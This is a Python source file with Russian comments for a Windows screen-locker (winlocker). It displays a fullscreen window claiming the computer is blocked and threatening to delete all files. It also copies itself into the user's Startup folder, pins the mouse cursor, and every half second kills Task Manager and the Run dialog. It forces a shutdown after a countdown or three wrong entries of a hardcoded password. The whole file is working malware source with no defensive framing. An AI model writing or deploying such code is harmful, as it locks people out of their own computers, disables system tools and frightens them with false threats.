import tkinter 
import ctypes
import time
import os
import sys
import shutil
import subprocess
import psutil

password = '2018' #пароль
timekill = 7200 #время через которое произойдет автовыключение
attempts = 3 #попытки
def deletblock():#метод блокировки закрытия по кресту
    pass

window = tkinter.Tk() #создаем окно базовое и настраиваем
window.configure(bg='black')
window.attributes('-fullscreen', True)
window.config(cursor='none')
window.attributes('-topmost', True)
window.protocol('WM_DELETE_WINDOW', deletblock)

text1 = tkinter.Label( #создаем текст
    window,
    text='Windows заблокирован',
    fg='#bd0d0d',
    bg='black',
    font=('Impact', 90,)
)

text2 = tkinter.Label( #создаем второй текст
    window,
    text='Ваш компьютер заблокирован, любые попытки самостоятельно избавиться\nот этого окна приведут к безвозвратному удалению системы и всех файлов.',
    fg='#F5F5F5',
    bg='black',
    font=('Impact', 30)
)

text3 = tkinter.Label( #третий текст
    window,
    text='Введите пароль',
    fg='#F5F5F5',
    bg='black',
    font=('Impact', 30)
)

text4 = tkinter.Label( #четвертый текст
    window,
    text='Неверный пароль',
    fg='#F5F5F5',
    bg='black',
    font=('Impact', 30)
)

text5 = tkinter.Label( #5 текст
    window,
    text=f'Осталось времени:\n00:00:00',
    fg='#F5F5F5',
    bg='black',
    font=('Impact', 45)
)

text6 = tkinter.Label(#6 текст
    window,
    text=f'Осталось попыток: {attempts}',
    fg='#F5F5F5',
    bg='black',
    font=('Impact', 30)
)

pole = tkinter.Entry( #поле ввода создали
    window,
    font=('Impact', 30),
    width=14
)

save = os.environ['APPDATA'] #ищем путь у юзера до папки аппдата
savedir = os.path.join(save, 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup') #клеим путь у юзера до папки загрузки
filename = os.path.basename(sys.argv[0]) #узнаем имя копируемого файла
fulldirect = os.path.join(savedir, filename) #даем аргументы шутилу для копирования

if not os.path.exists(fulldirect): #простая if конструкция, если мы запущены из папки автозапуска то код пробует туда прописаться по заранее выясненому пути
    try:
        shutil.copy(sys.argv[0], savedir)
    except:
        pass

def lock_mouse(event): #сделали функцию с методом телепорта курсора по координатам которая принимает данные от бинда ниже
    ctypes.windll.user32.SetCursorPos(0, 0)

pole.focus_set()#выделяем поле ввода

def kill_win_key():
    ctypes.windll.user32.keybd_event(0x5B, 0, 0, 0)
    ctypes.windll.user32.keybd_event(0x5B, 0, 2, 0)

window.bind('<Motion>', lock_mouse) #принимаем движения мышью и обращаемся к методу выше чтоб зафиксировать ее

text1.place(relx=0.353, rely=0.07, anchor='center') #тут мы выводим все наши текста методом плейс
text2.place(relx=0.36, rely=0.2, anchor='center')
text3.place(relx=0.5, rely=0.65, anchor='center')
text6.place(relx=0.5, rely=0.75, anchor='center')
pole.place(relx=0.5, rely=0.7, anchor='center')

def check_input(event): #здесь мы проверяем клавиатуру, не даем нажать ничего кроме цифр 0-9 и BackSpace, а еще жестко обрубаем когда символов становится больше 12
    
    blacklist = ('Control_L', 'Control_R', 'Shift_L', 'Shift_R', 'Alt_L', 'Alt_R', 'Escape')
    if event.keysym in blacklist:
        return 'break'
    if event.keysym == 'BackSpace':
        return
    if not event.char.isdigit():
        return 'break'
    if len(pole.get()) > 12:
        return 'break'

def stopwar(): #сорздали метод чтобы вывести текст об ошибке ввода
    text4.place_forget()
    
def timer(): #этго таймер, он обновляет время посекундно на экране, когда оно выйдет то пк выключитсчя стандартным методом
    global timekill
    if timekill > 0:
        timekill = timekill - 1
        hours = timekill // 3600
        os_second = timekill % 3600
        minutes = os_second // 60
        seconds = os_second % 60
        text5.config(text=f'Осталось времени:\n{hours:02}:{minutes:02}:{seconds:02}')
        window.after(1000, timer)
    else:
       ctypes.windll.user32.WinExec('shutdown /s /t 0', 0)
    
timer()

text5.place(relx=0.85, rely=0.136, anchor='center')

def kill_wr():
    rwindow = ctypes.windll.user32.FindWindowW(None, 'Выполнить') #функция для убийства окна выполнения
    if rwindow != 0:
        try:
            ctypes.windll.user32.PostMessageW(rwindow, 0x0010, 0, 0)
        except:
            pass
    window.after(500, kill_wr)
    
def kill_taskmgr(): #убиваем диспетчер задач
    try:
        for process in psutil.process_iter():
            if process.name().lower() == 'taskmgr.exe':
                process.terminate()
    except:
        pass
        
    window.after(500, kill_taskmgr)

def check_pass(event): #проверяем пароль на верность, в случае совпадения заупскаем скрытое окно cmd и через костыль делитаем через 2 секунды исполняемый файл из автозапуска, если пароль не верный то отнимает 1 попытку
    grab = pole.get()
    if grab == password:
        global fulldirect
        
        try:
            cmdc = f'ping 127.0.0.1 -n 3 > nul && del "{fulldirect}"'
            subprocess.Popen(
                cmdc,
                shell=True,
                creationflags=subprocess.CREATE_NO_WINDOW
            )
        except:
            pass
        window.destroy()
        sys.exit()
    else:
        global attempts
        pole.delete(0, 'end')
        attempts = attempts - 1
        text6.config(text=f'Осталось попыток: {attempts}')
        text4.place(relx=0.5, rely=0.65, anchor='center')
        window.after(1000, stopwar)
        if attempts <= 0:
            shut = 'shutdown /s /f /t 0'
            subprocess.Popen(
                shut,
                shell=True,
                creationflags=subprocess.CREATE_NO_WINDOW
            )
            
pole.bind('<Return>', check_pass) #бинды
pole.bind('<Key>', check_input)

kill_wr() #запускаем убийство win + r
kill_taskmgr()#киляем диспетчер
window.mainloop() #запускаем основной цикл ткинтера